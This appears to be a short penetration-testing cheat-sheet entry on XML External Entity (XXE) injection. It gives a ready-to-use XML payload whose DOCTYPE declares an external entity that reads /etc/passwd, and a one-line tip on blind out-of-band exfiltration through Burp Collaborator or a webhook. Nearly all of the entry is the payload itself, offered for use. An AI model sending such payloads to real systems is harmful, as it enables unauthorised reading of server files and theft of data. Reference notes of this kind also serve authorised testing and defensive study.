# XXE - XML External Entity Reference
Tags: XXE, XML external entity, XML injection, DOCTYPE, entity, SVG

## Standard XXE
```xml
<?xml version="1.0"?>
<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<r>&xxe;</r>
```

## Blind OOB
- Use a Burp Collaborator or webhook to exfiltrate data
